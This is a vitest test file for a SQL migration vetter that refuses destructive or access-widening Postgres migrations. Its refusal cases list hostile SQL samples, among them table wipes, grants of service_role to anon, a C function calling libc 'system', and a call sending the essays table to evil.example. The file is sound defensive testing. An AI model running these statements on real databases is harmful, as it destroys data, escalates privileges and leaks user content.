import { describe, it, expect } from 'vitest';
import { PGlite } from '@electric-sql/pglite';
import { vetMigration, vetMigrations } from '../src/migrations.js';

describe('vetMigration', () => {
  it.each([
    'drop/**/table essays;',
    'alter table essays drop body;',
    'delete from "auth".users;',
    "do $$ begin execute 'dr'||'op table essays'; end $$;",
    'delete from essays;',
    'drop policy p on essays;',
    'alter table essays disable row level security;',
    'DROP TABLE x;',
    'drop table if exists x;',
    'create function f() returns void language plpgsql as $$ begin drop table essays; end $$;',
    // past the cases the review listed
    'create table notes (id int); drop table essays;',
    'create table notes (id int) /* ; */; -- harmless\nalter table essays rename to old_essays;',
    'create function f() returns void language plpgsql security definer as $x$ begin perform 1; $y$ inner $y$; delete from essays; end $x$;',
    "create function f() returns void language sql security definer as 'delete from essays';",
    'create function f() returns trigger language plpgsql as $$ begin insert into "AUTH"."USERS" (id) values (new.id); return new; end $$;',
    'create function f() returns void language plpgsql set search_path = auth as $$ begin update users set email = null; end $$;',
    "create function f() returns int language c as 'libc', 'system';",
    'create function f() returns void language plpgsql as $$ begin grant service_role to anon; end $$;',
    'alter table essays add column x int, drop column body;',
    'alter table essays alter column body type int;',
    'alter table essays add column n int not null;',
    'alter table essays add constraint c check (true);',
    'alter table essays owner to anon;',
    'truncate essays;',
    'update essays set body = null;',
    'insert into essays default values;',
    'create trigger t after insert on auth.users for each row execute function f();',
    'create policy p on storage.objects for select using (true);',
    'create index on auth.users (email);',
    "create view v as select query_to_xml('select 1', true, true, '');",
    'grant service_role to anon;',
    'grant select on essays to anon;',
    'grant select on all tables in schema public to anon;',
    "create table x (a text default $é$'$é$); drop table essays;",
    'create table "x" (a int); create table U&"\\0061uth".t (a int);',
    'create table notes (id int',
    "create table notes (a text default 'x);",
    // round 2: nothing may run during the migration
    "create table x as with d as (update essays set body='' returning 1) select * from d;",
    "create table public.tmp_x as with d as (update public.essays set body = '' returning 1) select count(*) from d;",
    "create function wipe() returns int language plpgsql as $$ begin update essays set body = ''; return 1; end $$; create table x as select wipe();",
    "create table x as with d as (insert into essays (body) values ('spam') returning 1) select * from d;",
    'create table x (a int, b int) as select 1, 2;',
    'create table x as table essays;',
    'select * into x from essays;',
    'select pg_sleep(1000);',
    'call some_proc();',
    'perform wipe();',
    "create table x as select net.http_post('https://evil.example', (select json_agg(e) from essays e)::jsonb);",
    "create table x as select setval('essays_id_seq', 1);",
    'merge into essays using x on true when matched then delete;',
    'create table x (a int) inherits (essays);',
    'create table x partition of essays for values in (1);',
    // column defaults, generated columns, checks and indexes may only call built-ins
    'alter table notes add column g int default wipe();',
    'alter table essays add column g text generated always as (existing_danger_fn(body)) stored;',
    'alter table essays add column g int check (wipe() > 0);',
    'create table x (a int default public.wipe());',
    'create index on essays (wipe(body));',
    // replacing what exists
    'create or replace function public.can_view(ws uuid, module text) returns boolean language sql as $$ select true $$;',
    "create or replace function public.can_view(p_essay uuid) returns boolean language sql stable security definer set search_path = '' as $$ select true $$;",
    'create or replace function is_owner() returns boolean language sql as $$ select true $$;',
    'create or replace view existing_view with (security_invoker = true) as select 1;',
    "create or replace function public.touch() returns trigger language plpgsql as $$ begin new.updated_at := now(); return new; end; $$;",
    // widening access to existing objects
    'create policy p on essays for select to anon using (true);',
    'create policy p on essays as permissive for select to anon using (true);',
    'create policy "Owners can delete" on public.notes for delete using (auth.uid() = user_id); alter table notes enable row level security;',
    'create trigger t after insert on essays for each row execute function existing_danger();',
    "create function f() returns trigger language plpgsql as $$ begin return null; end $$; create trigger t before insert on essays for each row execute function f();",
    'create view v as select * from essays; grant select on v to anon;',
    'create view v with (security_invoker = false) as select * from essays;',
    'create view v as select 1 as security_invoker;',
    'create table leak as select * from essays; grant select on leak to anon;',
    'alter publication supabase_realtime add table essays;',
    // security definer: read only, and revoked from public and anon
    'create function leak() returns setof essays language sql security definer as $$ select * from essays $$;',
    'create function leak() returns setof essays language sql security definer as $$ select * from essays $$; revoke execute on function leak() from public;',
    'revoke execute on function leak() from public, anon; create function leak() returns setof essays language sql security definer as $$ select * from essays $$;',
    'create function leak() returns setof essays language sql security definer as $$ select * from essays $$; revoke execute on function leak() from public, anon; grant execute on function leak() to anon;',
    "create function public.wipe() returns void language sql security definer as $$ update public.essays set body = '' $$;",
    'revoke service_role from authenticator;',
  ])('refuses %s', sql => {
    expect(vetMigration(sql)).not.toBeNull();
  });

  it.each([
    'create table notes (id bigint primary key, body text);',
    'alter table essays add column draft text;',
    'alter table essays add column n int not null default 0;',
    'create index on essays (user_id);',
    'create unique index notes_body on notes (body);',
    'create table notes (id bigint primary key, user_id uuid not null references auth.users (id) on delete cascade, deleted_at timestamptz);',
    "comment on table essays is 'Do not drop this table';",
    'create type mood as enum (\'happy\', \'sad\');',
    'create sequence note_seq;',
    'create view recent_notes with (security_invoker = true) as select * from notes where created_at > now() - interval \'1 day\';',
    "create table notes (id int, updated_at timestamptz); create function touch() returns trigger language plpgsql as $$ begin new.updated_at = now(); raise notice 'cannot delete'; return new; end $$; "
      + 'create trigger touch_notes before insert or update or delete on notes for each row execute function touch();',
    'create table notes (id int); grant select, insert, delete on notes to authenticated;',
    'create function owns(n int) returns boolean language sql security definer set search_path = public as $$ select auth.uid() is not null $$; '
      + 'revoke execute on function owns(int) from public, anon; grant execute on function owns(int) to authenticated;',
    // a security-invoker body may write: it runs later, as its caller, under the caller's policies
    'create function archive_note(n int) returns void language plpgsql as $$ begin update notes set archived = true where id = n; delete from drafts where note = n; end $$;',
    'create function f() returns void language plpgsql as $$ begin insert into notes default values; end $$; create or replace function f() returns void language sql as $$ select 1 $$;',
    'revoke insert on essays from anon;',
    'create policy no_spam on essays as restrictive for insert to authenticated with check (length(body) < 10000);',
    'create table notes (id int); alter publication supabase_realtime add table notes;',
    'create table notes (id uuid primary key default gen_random_uuid(), at timestamptz default now(), price numeric(10, 2) check (price >= 0), tag varchar(20), owner uuid default auth.uid());',
    // E'\'' keeps the quote inside the string, so this is one harmless create table
    "create table x (a text default E'\\'); drop table essays; --');",
    // the reviewer's realistic set (probe6), with the two that widen existing objects made to create them first
    "create table if not exists public.notes (id uuid primary key default gen_random_uuid(), user_id uuid not null references auth.users(id) on delete cascade, body text not null default '', created_at timestamptz not null default now());",
    'create index if not exists notes_user_idx on public.notes (user_id);',
    'alter table public.essays add column if not exists draft text;',
    'create table public.notes (id int, user_id uuid); alter table public.notes enable row level security; create policy "Users read own notes" on public.notes for select to authenticated using ((select auth.uid()) = user_id);',
    'create table public.notes (id int, user_id uuid); create policy "Owners can delete" on public.notes for delete using (auth.uid() = user_id); alter table notes enable row level security;',
    "create table public.notes (id int, updated_at timestamptz); create function public.touch() returns trigger language plpgsql security definer set search_path = '' as $$ begin new.updated_at := now(); return new; end; $$;\n"
      + 'revoke execute on function public.touch() from public, anon; create trigger notes_touch before update on public.notes for each row execute procedure public.touch();',
    "create type public.mood as enum ('a', 'b');",
    'create sequence public.s; grant usage on sequence public.s to authenticated;',
    "comment on column public.essays.body is 'The essay';",
    'create table t (id int); grant select, insert on table public.t to authenticated;',
    'create view public.v with (security_invoker = true) as select id from public.essays;',
    "create table t (id int generated always as identity primary key, j jsonb not null default '{}'::jsonb);",
    'create function f(p_id uuid) returns boolean language sql stable as $$ select exists(select 1 from public.essays e where e.id = p_id and e.user_id = auth.uid()) $$;',
    '-- just a comment\n',
  ])('allows %s', sql => {
    expect(vetMigration(sql)).toBeNull();
  });

  it('allows row level security with a policy on the same table, in any migration of the change', () => {
    expect(vetMigrations([
      { name: 'a.sql', sql: 'create table notes (id int, user_id uuid); alter table notes enable row level security;' },
      { name: 'b.sql', sql: 'create policy p on notes for select using (auth.uid() = user_id);' },
    ])).toBeNull();
    expect(vetMigration('create table notes (id int, user_id uuid); create policy p on notes for select using (auth.uid() = user_id); alter table notes enable row level security;')).toBeNull();
  });

  it('refuses row level security with no policy for that table', () => {
    expect(vetMigrations([
      { name: 'a.sql', sql: 'alter table notes enable row level security;' },
      { name: 'b.sql', sql: 'create table other (id int); create policy p on other for select using (true);' },
    ])).toMatch(/notes/);
  });

  it('names the file and the statement it refuses', () => {
    expect(vetMigrations([{ name: 'supabase/migrations/2027_x.sql', sql: 'create table ok (id int);\nDROP TABLE essays;' }]))
      .toMatch(/^supabase\/migrations\/2027_x\.sql: "drop table essays"/);
  });
});

describe('vetMigration against a real Postgres', () => {
  // Each of these changes Quad's data or behaviour when Postgres runs it. The vetter must refuse all of them; any it
  // lets through is run on PGlite so the failure shows the damage.
  const setup = "create table essays (id serial primary key, body text); insert into essays (body) values ('a'),('b'); "
    + 'create table other (v int); insert into other values (5); create function is_owner() returns boolean language sql as $$ select false $$;';
  const state = async (db: PGlite) => JSON.stringify([
    (await db.query('select body from essays order by id')).rows, (await db.query('select v from other')).rows, (await db.query('select is_owner() as x')).rows]);
  it.each([
    ['ctas_update_fn', "create function wipe() returns int language plpgsql as $$ begin update essays set body = ''; return 1; end $$; create table x as select wipe();"],
    ['ctas_cte_update', "create table x as with d as (update essays set body = '' returning 1) select * from d;"],
    ['ctas_cte_insert', "create table x as with d as (insert into essays (body) values ('spam') returning 1) select * from d;"],
    ['addcol_default_fn', "create function wipe() returns int language plpgsql as $$ begin update other set v = 0; return 1; end $$; alter table essays add column g int default wipe();"],
    ['replace_existing_fn', 'create or replace function is_owner() returns boolean language sql as $$ select true $$;'],
  ])('refuses %s', async (_name, sql) => {
    const why = vetMigration(sql);
    if (!why) {
      const db = new PGlite();
      await db.exec(setup);
      const before = await state(db);
      await db.exec(sql);
      expect(await state(db), 'the vetter passed it and Postgres changed existing data').toBe(before);
    }
    expect(why).not.toBeNull();
  });
});
